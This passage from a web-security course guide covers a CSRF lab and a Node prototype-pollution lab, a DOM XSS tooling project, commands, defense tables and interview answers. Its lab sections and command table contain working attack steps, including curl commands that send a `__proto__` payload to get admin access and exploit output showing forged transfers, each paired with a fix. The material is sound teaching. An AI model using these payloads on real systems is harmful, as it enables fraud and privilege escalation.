2. Three attacker pages submit the form through `Browser.submit_form()`: `evil.example`, `blog.bank.example`, and `blog.bank.example` with `legacy=True` (an old browser that sends no `Origin` and no `Sec-Fetch-*`, to isolate the token defense).
3. Success = **money moved** (balance went down), not anything the attacker reads.

Real output (from `test.sh`, run while writing this sheet):
```
[*] cross-site attacker https://evil.example: cookie attached=True -> 200 sent 300 to mallory
[*] same-site attacker (compromised subdomain) https://blog.bank.example: cookie attached=True -> 200 sent 300 to mallory
[*] same-site attacker, legacy browser (no Origin/Sec-Fetch) https://blog.bank.example: cookie attached=True -> 200 sent 300 to mallory
[*] victim balance 1000 -> 100
EXPLOIT SUCCEEDED: forged transfer executed
```
All three worked: 3 × 300 = 900 moved, 1000 → 100. The cookie was attached even for `evil.example` because it's `SameSite=None`.

**How the browser model decides on cookies** (`csrf_browser.py`):
```python
if not same_site:
    if c["samesite"] == "strict": continue
    if c["samesite"] == "lax":
        lax_ok   = top_level and method == "GET"
        lax_post = top_level and method == "POST" and not c["explicit"] and time.time()-c["set_at"] < 120
        if not (lax_ok or lax_post): continue
```
- Cross-site + Strict → never sent.
- Cross-site + Lax → sent only for a top-level GET, or a top-level POST within 120 s **if SameSite wasn't set explicitly** (Chrome's Lax+POST window).
- A cookie with no SameSite counts as Lax.
- It also sets `Sec-Fetch-Site` (`same-origin` / `same-site` / `cross-site`) and, on POSTs, `Origin`, unless `legacy=True`.

> Model simplification: "site" is computed as the **last two labels** of the hostname. Real browsers use the Public Suffix List (so `foo.co.uk` and `bar.co.uk` are different sites). Fine for this lab's names.

**The fix** (`patched/server.py`), three layers:
```python
APP_ORIGIN = os.environ.get("APP_ORIGIN", "https://app.bank.example")   # line 27
CSRF_KEY = os.urandom(32)                                                # line 28: 32 random bytes
COOKIE = "__Host-session"

def csrf_token(session_id):                                              # line 36
    return hmac.new(CSRF_KEY, session_id.encode(), hashlib.sha256).hexdigest()

def origin_ok(self):                                                     # line 65
    origin = self.headers.get("Origin")
    if origin is not None and origin != APP_ORIGIN:
        return False, f"Origin {origin!r} not allowed"
    site = self.headers.get("Sec-Fetch-Site")
    if site is not None and site != "same-origin":
        return False, f"Sec-Fetch-Site={site}"
    return True, "ok"
```
- `GET /transfer` now embeds `<input type="hidden" name="csrf_token" value="{csrf_token(sid)}">` (line 84).
- `POST /login` sets `__Host-session=<id>; Path=/; Secure; HttpOnly; SameSite=Lax` (line 97), and also runs `origin_ok()` (login CSRF is a thing too) and compares the password with `hmac.compare_digest` (constant time).
- `POST /transfer`: session → `origin_ok()` (403 if bad) → `hmac.compare_digest(f.get("csrf_token", ""), csrf_token(sid))` (line 107, 403 "bad token") → then the transfer. Also adds `Cache-Control: no-store` and rejects a non-numeric amount with 400.

**Against the patched bank** (real output, run while writing this sheet):
```
[*] cross-site attacker https://evil.example: cookie attached=False -> 401 login first
[*] same-site attacker (compromised subdomain) https://blog.bank.example: cookie attached=True -> 403 CSRF check failed: Origin 'https://blog.bank.example' not allowed
[*] same-site attacker, legacy browser (no Origin/Sec-Fetch) https://blog.bank.example: cookie attached=True -> 403 CSRF check failed: bad token
[*] victim balance 1000 -> 1000
EXPLOIT FAILED
```
**The whole lesson in three lines:**
| Attacker | What happened | Layer that stopped it |
|---|---|---|
| `evil.example` (cross-site) | No cookie attached → 401 "login first" | 1. SameSite=Lax |
| `blog.bank.example` (same site) | Cookie attached (it *is* same-site), but `Origin` is wrong → 403 | 2. Exact-Origin check |
| `blog.bank.example`, old browser | Cookie attached, no headers to check, no token → 403 | 3. Synchronizer token |

Each attacker fails at a **different** layer, which proves the layers are independent. LAB.md step 3 asks you to comment out one at a time and watch the matching attacker get through.

The real user passes all three: their browser sends `Origin: https://app.bank.example` and `Sec-Fetch-Site: same-origin`, and they *can* read their own form, so they have the token. Real output: `legit transfer -> 200 sent 10 to mallory; balance 1000 -> 990`.

**Why each layer works:**
- SameSite=Lax: the browser doesn't attach the cookie to cross-site POSTs at all.
- `Origin` / `Sec-Fetch-Site` are forbidden headers: page JavaScript can't set or fake them.
- The token is a secret the attacker's page can't read (SOP). The HMAC binding means the attacker's own token doesn't work for the victim.
- `__Host-` stops a sibling subdomain from **planting** a session cookie in the first place (login CSRF / session fixation).

**What the fix does NOT cover:**
- **XSS on `https://app.bank.example`:** script on the bank's own origin can read the token, and the browser sends the right `Origin`.
- **State-changing GETs:** Lax still sends cookies on top-level GET navigations, so `GET /logout` or `<img src=/admin/delete?id=1>` wouldn't be protected. Never change state on GET.
- **Missing headers:** the code treats "no `Origin`" as allowed; the token is the backstop.

**Detection ideas:** count 403 "CSRF check failed" by reason; a spike of `Origin` mismatches from one external origin = a campaign; mismatches from your own subdomains = maybe a compromised subdomain; alert on state-changing requests with `Sec-Fetch-Site: cross-site`.

**What test.sh checks:**
1. Vulnerable: `exploit.py` must exit **0** with `EXPLOIT SUCCEEDED`.
2. Patched: must exit **1** with `EXPLOIT FAILED` (checked while writing this sheet: exit code 1).
3. Functional: `exploit.py --legit` reads the token from `GET /transfer`, sends 10 to mallory, and requires status 200 and the balance to drop by exactly 10.

Result: **PASS**.

**Common mistakes:**
| Symptom | Cause | Fix |
|---|---|---|
| Vulnerable server shows `cookie attached=False` for evil.example | You changed the vulnerable cookie to Lax | The vulnerable cookie must be `SameSite=None`; that's the bug |
| Patched lets the sibling through | `origin_ok` compares *site*, or allows `Sec-Fetch-Site` other than `same-origin` | Compare the exact `Origin` to `APP_ORIGIN`; reject `Sec-Fetch-Site` ≠ `same-origin` |
| Legit transfer fails with 403 bad token | Token not embedded, or not bound to the same session | Embed `csrf_token(sid)` in GET /transfer, compare with `compare_digest` |
| Legit transfer fails with 401 | `__Host-` cookie rejected | `__Host-` needs `Secure`, `Path=/`, no `Domain` |
| Balance looks wrong between runs | State is in memory | Restart the server |
| `Address already in use` | Old server on 19082 | `kill %1` or `pkill -f "server.py 19082"` |

**Stretch goals:** a JSON API variant, showing a cross-site form can't send `application/json` without a preflight, and why "just require JSON" is fragile (a lenient framework parsing `text/plain` as JSON); implement double-submit cookies and break them with cookie tossing, then fix with signing or `__Host-`; add a state-changing `GET /logout` and show Lax doesn't protect it.

---

### Lab 08.3: Prototype pollution in a Node deep-merge

[LAB.md](../modules/08-client-side/labs/prototype-pollution-merge/LAB.md) · [SOLUTION.md](../modules/08-client-side/labs/prototype-pollution-merge/SOLUTION.md) · ★★★☆☆ · 45–60 min · port **19083** · Node 18+ (`node` on PATH or `/opt/node22/bin/node`), Python 3 for the exploit · folder `modules/08-client-side/labs/prototype-pollution-merge`

**Goal:** pollute `Object.prototype` so **every** object in the process inherits `isAdmin: true`, then read `/api/admin`. Fix the merge **and** the authorization check.

**The setup** (`vulnerable/server.js`):
- `POST /api/settings`: JSON body merged into a global `settings = { theme: 'light', notifications: { email: true } }` with `deepMerge`.
- `GET /api/admin`: builds a fresh session `{ user: 'guest' }`; sets `isAdmin = true` only if header `x-admin-key: real-admin-key-123`. Admins get `FLAG{polluted_prototype_admin}`.
- `GET /api/probe`: reports whether a brand-new `{}` inherits `isAdmin` (`{"emptyObjectHasIsAdmin": ...}`). The "did pollution land?" oracle.

**The two bugs:**
1. `vulnerable/merge.js` line 13: `for (const key in source) {  // BUG: no key filtering`. When the key is `"__proto__"`, line 16 `deepMerge(target[key], source[key])` recurses into `Object.prototype`.
2. `vulnerable/server.js` line 20: `return Boolean(session.isAdmin);  // BUG: inherited property counts`.

The merge's shape matches `lodash.merge` < 4.17.11, `jQuery.extend(true, ...)` < 3.4.0, `hoek` < 5.0.3, and countless hand-rolled versions.

**The attack, step by step:**
```bash
cd modules/08-client-side/labs/prototype-pollution-merge
node vulnerable/server.js 19083 &          # or /opt/node22/bin/node
curl -s localhost:19083/api/admin; echo
curl -s localhost:19083/api/probe; echo
curl -s -X POST localhost:19083/api/settings -H 'Content-Type: application/json' -d '{"__proto__":{"isAdmin":true}}'; echo
curl -s localhost:19083/api/probe; echo
curl -s localhost:19083/api/admin; echo
```
SOLUTION.md's output:
```
{"error":"admins only"}
{"emptyObjectHasIsAdmin":false}
{"ok":true,"settings":{"theme":"light","notifications":{"email":true}}}
{"emptyObjectHasIsAdmin":true}
{"report":"FLAG{polluted_prototype_admin}"}
```
1. Before: guest is refused; `{}` has no `isAdmin`.
2. The settings reply looks **normal**: `isAdmin` isn't in `settings`, because it was written to `settings`'s *prototype*.
3. Now every new `{}` inherits `isAdmin`.
4. The guest gets the flag, with no admin key.

Pollution sticks until the process restarts (`kill %1`).

**Why JSON is the danger** (real output, run while writing this sheet):
```bash
node -e 'const {deepMerge}=require("./vulnerable/merge.js");
deepMerge({}, JSON.parse("{\"__proto__\":{\"x\":1}}"));
console.log("({}).x =", ({}).x);
const lit = {__proto__:{y:2}};
console.log("literal own keys:", Object.keys(lit), " ({}).y =", ({}).y);'
```
```
({}).x = 1
literal own keys: []  ({}).y = undefined
```
`JSON.parse` makes a real own key `"__proto__"` → pollution. The literal `{__proto__:{y:2}}` has **no own keys** (in a literal, `__proto__:` just sets the prototype), so there's nothing for the merge to walk.

**Why `constructor.prototype` doesn't work on *this* merge** (real output, run while writing this sheet):
```
({}).z = undefined  typeof ({}).constructor: function
```
To walk `constructor` → `prototype`, the merge would have to recurse into `target.constructor`, which is the `Object` **function**. This merge's `isObject(v)` is `v !== null && typeof v === 'object'`, and `typeof` a function is `'function'`, so it returns false and the merge just overwrites instead of recursing. Old lodash treated functions as objects, so *its* `constructor.prototype` path worked (LAB.md stretch goal 1).

**The exploit** (`exploit/exploit.py`): checks `/api/admin` (403), sends `{"constructor": {"prototype": {"isAdmin": true}}}` then `{"__proto__": {"isAdmin": true}}`, checks `/api/probe` after each, then `/api/admin` again. Success = status 200 and `FLAG` in the report.

Real output vs vulnerable (from `test.sh`, run while writing this sheet):
```
[*] before: /api/admin -> 403 {'error': 'admins only'}
[*] sent {"constructor": {"prototype": {"isAdmin": true}}} -> 200; ({}).isAdmin === true ? False
[*] sent {"__proto__": {"isAdmin": true}} -> 200; ({}).isAdmin === true ? True
[*] after:  /api/admin -> 200 {'report': 'FLAG{polluted_prototype_admin}'}
EXPLOIT SUCCEEDED: prototype polluted, admin check bypassed
```
The `constructor` attempt is ignored (`False`); the `__proto__` attempt flips the probe to `True`.

**Fix 1, the merge** (`patched/merge.js`):
```js
const FORBIDDEN = new Set(['__proto__', 'constructor', 'prototype']);

function isPlainObject(v) {
  if (v === null || typeof v !== 'object') return false;
  const proto = Object.getPrototypeOf(v);
  return proto === Object.prototype || proto === null;
}

function deepMerge(target, source) {
  for (const key of Object.keys(source)) {          // own enumerable keys only
    if (FORBIDDEN.has(key)) continue;
    const value = source[key];
    if (isPlainObject(value)) {
      const existing = Object.prototype.hasOwnProperty.call(target, key) ? target[key] : undefined;
      const dest = isPlainObject(existing) ? existing : Object.create(null);
      target[key] = deepMerge(dest, value);
    } else {
      target[key] = value;
    }
  }
  return target;
}
```
| Change | Why it closes the hole |
|---|---|
| `FORBIDDEN` denylist (`__proto__`, `constructor`, `prototype`) | The only property names that reach a prototype. Skip them and the merge can't climb. |
| `Object.keys(source)` instead of `for...in` | Only the source's own keys, never inherited ones. (It does **not** remove an own `"__proto__"` key from JSON, which is why the denylist is also needed.) |
| `isPlainObject` (prototype is `Object.prototype` or `null`) | Recurse only into plain objects, not arrays, Dates or class instances. |
| `Object.create(null)` for new sub-objects | They have no prototype, so even a missed key has no chain to climb. |
| `hasOwnProperty.call(target, key)` | Checks for an own property safely, not through a possibly polluted lookup. |

**Fix 2, the gadget** (`patched/server.js` line 20):
```js
return Object.hasOwn(session, 'isAdmin') && session.isAdmin === true;   // own property only
```
Even if *another* library pollutes `Object.prototype`, this check ignores inherited properties.

**Why fix both:** Fix 1 stops this app being a pollution **source**. Fix 2 stops this check being a **gadget** for pollution from somewhere else. Defense in depth.

**Against the patched server** (real output, run while writing this sheet):
```
[*] before: /api/admin -> 403 {'error': 'admins only'}
[*] sent {"constructor": {"prototype": {"isAdmin": true}}} -> 200; ({}).isAdmin === true ? False
[*] sent {"__proto__": {"isAdmin": true}} -> 200; ({}).isAdmin === true ? False
[*] after:  /api/admin -> 403 {'error': 'admins only'}
EXPLOIT FAILED
```
And per SOLUTION.md, `curl -s localhost:19083/api/admin -H 'x-admin-key: real-admin-key-123'` still returns the flag: real admins still work.

**What the fix does NOT cover:**
- **Other sources:** `qs` (`a[__proto__][x]=1`, old versions), path setters (`_.set(obj, userPath, v)`, `dot-prop`, `object-path`), `Object.assign` into an object that's later spread.
- **Other gadgets:** polluted options reaching `child_process.spawn` (`shell` / `env` / `argv0` / `NODE_OPTIONS` → RCE), EJS `outputFunctionName`, client libraries turning a default into `innerHTML`.
- Process-wide hardening to consider: `Object.freeze(Object.prototype)` (test it), `node --disable-proto=delete`, `Map` for user-keyed data, schema validation rejecting unknown keys.

**Detection ideas:** request bodies or query strings containing `__proto__`, `constructor[prototype]` or `constructor.prototype`; a runtime canary comparing `Object.getOwnPropertyNames(Object.prototype)` with a startup snapshot; SCA for known-vulnerable libraries (LAB.md names lodash < 4.17.21, minimist < 1.2.6). (README §9.2 says `lodash.merge` < 4.17.11. Both are right: 4.17.11 fixed `merge`; later lodash versions up to 4.17.21 fixed other pollution and injection bugs, so 4.17.21 is the safe floor.)

**What test.sh checks:**
1. Finds Node (PATH or `/opt/node22/bin/node`); fails if there's none.
2. **Unit test** `exploit/unit_merge.js`: runs each `merge.js` in a **fresh Node process** (so pollution can't leak between tests) with both the `__proto__` and `constructor.prototype` payloads. Must show vulnerable pollutes, patched doesn't.
3. Exploit vs vulnerable must exit **0**; vs patched must exit **1**.
4. Functional: `exploit.py --legit` posts `{"theme": "dark", "notifications": {"sms": true}}` and requires `theme` = `dark` and `notifications` = `{"email": true, "sms": true}` (a real deep merge still works).

Real output (run while writing this sheet):
```
== unit: merge.js ==
vulnerable merge pollutes Object.prototype: true
patched merge pollutes Object.prototype:    false
...
== functional check vs patched ==
legit merge -> 200 {'ok': True, 'settings': {'theme': 'dark', 'notifications': {'email': True, 'sms': True}}}
PASS
```
Result: **PASS**.

**Common mistakes:**
| Symptom | Cause | Fix |
|---|---|---|
| `node: not found` | Node not installed | Install Node 18+ or use `/opt/node22/bin/node` |
| Pollution "won't go away" | It's process-wide | Restart the server |
| Your literal `{__proto__:{...}}` doesn't pollute | Literals set the prototype; no own key | Use `JSON.parse(...)` |
| `constructor.prototype` does nothing | `isObject` is false for functions | Expected here |
| Patched merge still pollutes | Only blocked `__proto__`, used `for...in`, or recursed into non-plain objects | All three names + `Object.keys` + `isPlainObject` + null-prototype objects |
| Still admin after fixing the merge | Gadget not fixed | `Object.hasOwn(s,'isAdmin') && s.isAdmin===true` |
| `Address already in use` | Old server on 19083 | `kill %1` or `pkill -f "server.js 19083"` |

**Stretch goals:** make `isObject` treat functions as objects so `constructor.prototype` works; find an RCE gadget with `child_process.spawn('ls', [], opts)` and polluted `shell`/`env`/`argv0` (recent Node versions removed some of these); a client-side variant polluting via `location.search` and finding a DOM library gadget that turns it into `innerHTML`.

---

### Project 08 (portfolio): `sinkwatch`, a DOM XSS and client-side security harness

[project.md](../modules/08-client-side/project.md). **The problem:** server-side scanners miss most modern XSS because it lives in client-side JavaScript. Build a tool that hooks a page's JavaScript sinks at runtime, feeds unique markers in through the sources, and reports source → sink flows. Ship a "policy kit" that fixes what it finds.

**Must have:**
1. **Instrumentation script** injected before page scripts (e.g. a headless browser's `addInitScript`, or a proxy rewriting HTML) that wraps sinks: `innerHTML`/`outerHTML` setters, `insertAdjacentHTML`, `document.write`, `eval`, `Function`, `setTimeout(string)`, `location` assignments, `src`/`href` setters, jQuery `html()`. Each call is checked for markers and reported with a stack trace.
2. **Source seeding:** markers in `location.hash`, query params, `window.name`, `document.referrer`, `localStorage`, and `postMessage` from a cross-origin frame. Record which marker reaches which sink.
3. **postMessage auditor:** list `message` listeners and report whether each checks `event.origin` (static heuristics + dynamic tests with hostile origins).
4. **Prototype pollution probe:** try `?__proto__[marker]=1`, `#constructor[prototype][marker]=1` and JSON bodies; detect with `({}).marker`.
5. **Report:** JSON + HTML with the flow, sink, stack trace and a minimal reproducing URL.
6. **Policy kit** (Python or Node middleware): strict nonce CSP with `require-trusted-types-for 'script'` in report-only mode, a CSP report collector, a Fetch Metadata resource-isolation policy, CSRF tokens. Tested using this module's labs.

**Nice to have:** Playwright headless crawling of same-origin links; an exploitability step that swaps markers for a payload calling a reporting function; a Trusted Types migration helper that groups violation reports by call site and suggests a policy.

**Milestones:** (1) sink hooks + marker matching on a fixture page with 5 planted DOM XSS bugs; (2) source seeding + postMessage auditing, finding all 5 with zero false positives on the fixed fixture; (3) prototype-pollution probe, validated with Lab 08.3; (4) policy kit + CSP/Trusted Types report collector with grouping; (5) a write-up migrating the fixture to enforced Trusted Types.

**A great version:** one-click repro URL and exact-line stack trace per finding; takes an app from "no CSP" to "enforced strict CSP + Trusted Types" through report-only phases with a dashboard; documents what it *doesn't* cover (server-side XSS, logic bugs); tests for both tool and middleware.

**Interview pitch:** *"I built runtime taint tracking for DOM XSS by hooking sinks and seeding sources with unique markers, so we get exact source-to-sink flows with stack traces. Then I built the fix path: CSP plus Trusted Types rolled out in report-only mode."* Be ready for: why DOM XSS evades server tools, mXSS, how Trusted Types shrinks the audit surface, and false positives vs false negatives in dynamic analysis.

---

## 5. Commands to remember

| Command | What it does | Where to run it |
|---|---|---|
| `bash test.sh` | Run one lab's check (vulnerable must fall, patched must hold, app must still work) | Mac, `lab` VM or container, inside the lab folder |
| `make test-labs M=08` | Run all three Module 08 lab tests | Repo root (Linux or Mac) |
| `python3 vulnerable/server.py 19081 &` | Start the vulnerable comment board | Mac or `lab` VM (lab 08.1 folder) |
| `curl -s -X POST localhost:19081/comment --data-urlencode 'author=...' --data-urlencode 'text=...'` | Post a comment; `--data-urlencode` keeps `<`, `"`, `&` intact | Mac or `lab` VM |
| `curl -s localhost:19081/ \| grep -A1 bob` | See how a stored comment was rendered | Mac or `lab` VM |
| `curl -s -D - -o /dev/null localhost:19081/` | Show only the response headers (check the CSP) | Mac or `lab` VM |
| `python3 exploit/exploit.py <port>` | Run a lab's exploit (exit 0 = succeeded) | Mac or `lab` VM |
| `python3 exploit/exploit.py <port> --legit` | Functional check: the app still works for real users | Mac or `lab` VM |
| `node vulnerable/server.js 19083 &` | Start the vulnerable settings service | Mac or `lab` VM (`/opt/node22/bin/node` in the course image) |
| `curl -s -X POST localhost:19083/api/settings -H 'Content-Type: application/json' -d '{"__proto__":{"isAdmin":true}}'` | Send the prototype pollution payload | Mac or `lab` VM |
| `curl -s localhost:19083/api/probe` | Did a fresh `{}` inherit `isAdmin`? | Mac or `lab` VM |
| `node -e '...'` | Try merge behaviour in a fresh process | Mac or `lab` VM |
| `node --disable-proto=delete server.js` | Run Node with the `__proto__` accessor removed | anywhere with Node |
| `kill %1` / `pkill -f "server.py 1908"` | Stop a lab server (fixes `Address already in use`) | same shell |
| `diff -u vulnerable/server.py patched/server.py` | See exactly what the fix changed | any |
| `grep -rn "innerHTML\|outerHTML\|insertAdjacentHTML\|document.write\|eval(\|dangerouslySetInnerHTML\|v-html" src/` | Code-review grep for DOM XSS sinks | any codebase |
| `grep -rn 'addEventListener("message"' src/` | Find `postMessage` receivers to check for `e.origin` | any codebase |

---

## 6. Defense in depth

| Control | Layer | Stops | Does NOT stop |
|---|---|---|---|
| **Auto-escaping templates + contextual encoding** | Server render | Reflected/stored XSS in HTML and attribute contexts | URL/JS/CSS contexts handled wrongly; escape hatches (`\|safe`); DOM XSS |
| **URL scheme allowlist** | Server/client | `javascript:` / `data:` URL XSS; open-redirect-to-script | Malicious paths on your own origin |
| **HTML sanitizer** (DOMPurify / nh3) | Client/server | XSS in intentionally rich HTML | mXSS when outdated, or when output is changed after sanitizing |
| **Trusted Types** | Browser (via CSP) | DOM XSS via `innerHTML`, `eval`, script URLs | Logic bugs in your policy; abuses that don't use a sink |
| **Strict CSP** (nonce + `strict-dynamic`) | Browser | Running injected scripts and handlers | HTML-only injection (phishing, dangling markup); script gadgets |
| **`HttpOnly`** | Browser | Session cookie *theft* via XSS | Session *riding* via XSS (using it in place) |
| **SameSite=Lax/Strict** | Browser | Cross-site CSRF; framed logged-in UIs | Same-site attackers; state-changing GET |
| **Origin / Fetch Metadata checks** | Server | CSRF including same-site; XSSI; cross-site subresource abuse | XSS; old browsers (it fails open when headers are missing) |
| **Synchronizer / signed double-submit token** | Server | CSRF, including from old browsers | XSS (tokens are readable) |
| **`frame-ancestors` / X-Frame-Options** | Browser | Clickjacking | — |
| **Exact-origin `postMessage` checks + `e.source`** | Client | Cross-window injection and data theft | XSS on a trusted origin |
| **Safe merge / `Map` / frozen prototypes** | Server/client JS | Prototype pollution sources | Gadgets reached by *other* sources (fix gadgets too) |
| **SRI + self-hosting third-party JS** | Build/browser | A compromised CDN or third party | Malicious first-party code |

(XSSI = cross-site script inclusion: another site loads your JSON/JS as a `<script>` to read data from it.)

---

## 7. Common mistakes

1. **One escaping function for every context.** HTML-escaping a value that goes into `href`, a JS string or an `onclick` attribute doesn't protect it (see the context table).
2. **Escape hatches** (`|safe`, `dangerouslySetInnerHTML`, `v-html`) on "trusted" data that turns out to include user fields.
3. **Sanitizing on input and storing "clean" HTML**, then later concatenating it or rendering it in another context. Store raw; encode or sanitize **at output**.
4. **Regex-based HTML sanitizers or blocklists.** They remove `<script>` and miss `<svg onload>`.
5. **Thinking `HttpOnly` fixes XSS.** It only stops cookie theft; the script can still act as the user.
6. **CSRF protection only on forms, not JSON/AJAX endpoints**, or tokens checked only when present (`if token and token != expected` lets a request with *no* token through).
7. **Relying only on SameSite**, forgetting same-site subdomains and GET endpoints.
8. **Unsigned double-submit cookies.** Cookie tossing from a subdomain beats them.
9. **`postMessage` origin checks with `indexOf` / `startsWith` / unanchored regex**, or sending secrets to `'*'`.
10. **Merging request JSON into objects** (`Object.assign(user, req.body)`, deep merge) without filtering keys. That's prototype pollution, and mass assignment too (setting fields like `role` you never meant to expose; Module 09).
11. **JavaScript frame-busting instead of `frame-ancestors`.**
12. **Third-party scripts on authenticated pages** without SRI or isolation.

---

## 8. Interview questions, with short answers

**1. Reflected vs stored vs DOM-based XSS, and why is DOM XSS often invisible to server-side defenses?**
Reflected: the payload comes in the request and is echoed in the same response. Stored: it's saved (DB, file, log) and served to other users later. DOM-based: client JS reads an attacker-influenced source (`location.hash`, `postMessage`, `window.name`) and writes it to a dangerous sink (`innerHTML`, `eval`), all in the browser. It's invisible because sources like the URL fragment never reach the server, so server encoding, WAFs and logs never see it. Defenses must be in the client: safe sinks (`textContent`), sanitizers, Trusted Types.

**2. Why isn't `html.escape()` enough for `<a href="{{url}}">`?**
It protects the *attribute* context (stops `"` ending it). But the value is then parsed as a URL, and `javascript:alert(1)` has no characters HTML escaping changes, so clicking runs script. URL contexts need a scheme allowlist on the *parsed* URL (http, https, mailto, or relative paths) **and** attribute encoding. Watch for tricks the URL parser normalises: case, leading whitespace, and embedded tabs/newlines (`java\tscript:`), which the WHATWG parser strips.

**3. How do you safely put server data into an inline script?**
Don't build JS source by hand. Serialize with a JSON encoder, then replace `<`, `>`, `&`, U+2028 and U+2029 with `\uXXXX` so `</script>` and `<!--` can never appear. Better: put the JSON in `<script type="application/json" id="data">` (never executed) and read it with `JSON.parse(document.getElementById('data').textContent)`. Framework helpers do this: Jinja2 `|tojson`, Django `json_script`.

**4. What is mutation XSS and how do sanitizers defend against it?**
Sanitized HTML, once serialized and re-parsed (e.g. by `innerHTML`), produces a *different* DOM from the one the sanitizer checked. It uses parser quirks: namespace switching between HTML, SVG and MathML, `<noscript>`, table foster-parenting, `<style>`/`<title>` raw-text handling. DOMPurify defends by using the browser's own parser, checking namespace consistency, removing known-dangerous element/namespace combinations, and offering `RETURN_DOM` / `RETURN_TRUSTED_TYPE` to skip the second parse. In practice: keep it updated, sanitize right before the sink, never post-process the output.

**5. What are Trusted Types and how do they change the economics of DOM XSS?**
Enabled with `Content-Security-Policy: require-trusted-types-for 'script'`. DOM XSS sinks (`innerHTML`, `eval`, `script.src`, ...) reject plain strings and accept only `TrustedHTML`, `TrustedScript`, `TrustedScriptURL`. Those can only be made by named policies from `trustedTypes.createPolicy`, which the CSP can allowlist. You audit a handful of policies instead of thousands of sinks, and the browser blocks and reports any missed sink at runtime. Roll out in report-only mode first.

**6. Does a strict CSP make output encoding unnecessary?**
No. CSP is defense in depth. It doesn't stop HTML injection for phishing, dangling-markup exfiltration, script gadgets in trusted libraries, DOM XSS through your own nonce'd code, or pages where the policy isn't applied (e.g. a JSON endpoint rendered as HTML because `nosniff` is missing). Nonce leaks or reuse (cached pages) also defeat it. Encode correctly first; CSP limits the damage of the bugs you'll miss.

**7. Explain CSRF and the conditions it needs.**
The victim's browser sends a state-changing request to a site where they're logged in, using credentials the browser attaches automatically (usually cookies). Needs: (1) ambient authentication (cookies, HTTP auth, client certs, IP allowlists); (2) predictable parameters (no unguessable token); (3) a request a cross-site page can make without a CORS preflight (form POST with urlencoded, multipart or text/plain body, or a GET). The attacker never reads the response, so SOP doesn't help.

**8. SameSite vs Origin checking vs CSRF tokens: which would you deploy?**
All three, layered. SameSite=Lax is cheap and blocks cross-site POSTs in modern browsers, but not same-site attackers or state-changing GETs. Origin/Fetch-Metadata checks are stateless, unforgeable headers that stop same-site attackers if you compare **exact origins**, but some clients omit them. Synchronizer or signed double-submit tokens work regardless of browser and stop every non-XSS attacker, at the cost of state and plumbing. So: SameSite=Lax + `__Host-` cookies + Origin check + framework token on every state-changing endpoint. None survives XSS.

**9. Why is the unsigned double-submit cookie pattern weak?**
It compares a cookie value with the same value in a header or field, trusting that only same-origin JS can read the cookie to copy it. But an attacker who can *write* cookies for your domain (a sibling subdomain setting `Domain=example.com`, an HTTP MITM before HSTS, a cookie-injection bug) plants a known value and submits the match. Fix: sign the token and bind it to the session (HMAC(session_id)), or use the `__Host-` prefix so siblings can't set it.

**10. How does clickjacking work and what's the correct fix?**
Your page is loaded in a transparent iframe over decoy UI, so the victim's click (or drag, or keystrokes) lands on your real logged-in controls. Fix with a header: `Content-Security-Policy: frame-ancestors 'none'` (or `'self'` / specific partners), plus `X-Frame-Options: DENY` for old browsers. JS frame-busting is beaten by sandboxed iframes, `onbeforeunload` tricks and double framing. SameSite cookies add depth: cross-site iframes render logged out.

**11. Walk through server-side prototype pollution and how you'd find gadgets.**
A source lets attacker keys reach an assignment like `obj[k1][k2] = v` with `k1 = "__proto__"` (recursive merge, `_.set`, query parsers), writing onto `Object.prototype`, so every object inherits the property. Impact depends on gadgets: code that reads an optional property from a plain object and does something sensitive: auth flags, `child_process` options (`shell`, `env`, `NODE_OPTIONS`), template options (EJS `outputFunctionName`), HTTP client options. Find gadgets by grepping options objects passed to sensitive APIs, fuzzing with a polluted prototype and diffing behaviour, and reading published gadget lists. Fix sources (key filtering, `Object.create(null)`, `Map`) **and** gadgets (`Object.hasOwn`, explicit defaults).

**12. What's wrong with `if (event.origin.indexOf("example.com") !== -1)`?**
A substring match on a string the attacker partly controls. `https://example.com.evil.net` and `https://notexample.com` pass (and for URL-based checks, `https://evil.net/?example.com`). Compare the full origin with an exact allowlist (`new Set(["https://app.example.com"]).has(e.origin)`), also check `e.source`, validate `e.data`, use safe sinks. When sending, always pass an explicit `targetOrigin`; never send secrets to `"*"`.

**13. Why is an "only" open redirect sometimes high severity?**
It's a chaining tool. In OAuth, a loose `redirect_uri` check plus an open redirect on the client domain leaks codes or tokens to the attacker (implicit-flow tokens in the fragment survive redirects). In SSRF filters, an allowlisted host that redirects to internal addresses bypasses the filter if the fetcher follows redirects. It can bypass CSP host allowlists, turn cross-site into same-site navigations (SameSite bypass), and become DOM XSS if the target can be `javascript:`. Severity depends on what it chains with.

**14. A React app never uses `dangerouslySetInnerHTML`. Is it safe from XSS?**
Safer, not safe. JSX escapes text and attributes, but: `href={userUrl}` still accepts `javascript:` URLs (React warns but, as of React 18, doesn't block them); SSR with hydration data is vulnerable if state is serialized into `<script>` unsafely; refs with direct DOM changes (`ref.current.innerHTML`), third-party components, Markdown renderers and `eval`-style paths remain; CSS-in-JS with user values can inject CSS. Add URL sanitization, safe SSR serialization, ESLint security rules, CSP and Trusted Types.
> Update note (not in the README): React 19 blocks `javascript:` URLs in `href`/`src` instead of only warning. Still validate URLs yourself; don't depend on the framework version.

**15. How would you protect a JSON API with cookie auth against CSRF?**
Require `Content-Type: application/json` and reject everything else (forces a preflight for cross-origin callers). Make CORS allow only exact trusted origins (Module 06). Check `Origin` / `Sec-Fetch-Site` on state-changing methods. Cookies with `SameSite=Lax` (or Strict) and `__Host-`. For depth, a custom header or token the SPA sends (e.g. `X-CSRF-Token` read from a non-HttpOnly `__Host-` cookie and HMAC-bound to the session). Don't accept `text/plain` as JSON, and no state changes on GET.

**16. What's the risk of a third-party analytics script, and how do you reduce it?**
It runs with your origin's full powers: reads the DOM (PII, CSRF tokens), calls your APIs as the user, exfiltrates data. A vendor or domain compromise (Magecart, the 2024 polyfill.io takeover) hits every site using it. Mitigate: keep it off sensitive pages, self-host pinned versions, SRI for static files, widgets in sandboxed cross-origin iframes talking via validated `postMessage`, CSP (`strict-dynamic` trusts whatever your nonce'd loaders load, so keep that list tight), and inventory/monitor scripts (CSP reports, page-integrity monitoring).

---

## 9. If you remember nothing else

1. **XSS = attacker data reaches a sink the browser treats as code, in your origin.** Then the attacker can do anything the user can. `HttpOnly` only stops cookie theft.
2. **Encoding is per context.** HTML text and quoted attributes: entity-encode `& < > " '`. URLs: scheme allowlist. Inline script data: JSON plus `\u003c`. Never unquoted attributes, never event-handler attributes with user data.
3. **Use the framework's auto-escaping, and treat its escape hatches** (`|safe`, `dangerouslySetInnerHTML`, `v-html`) as red flags.
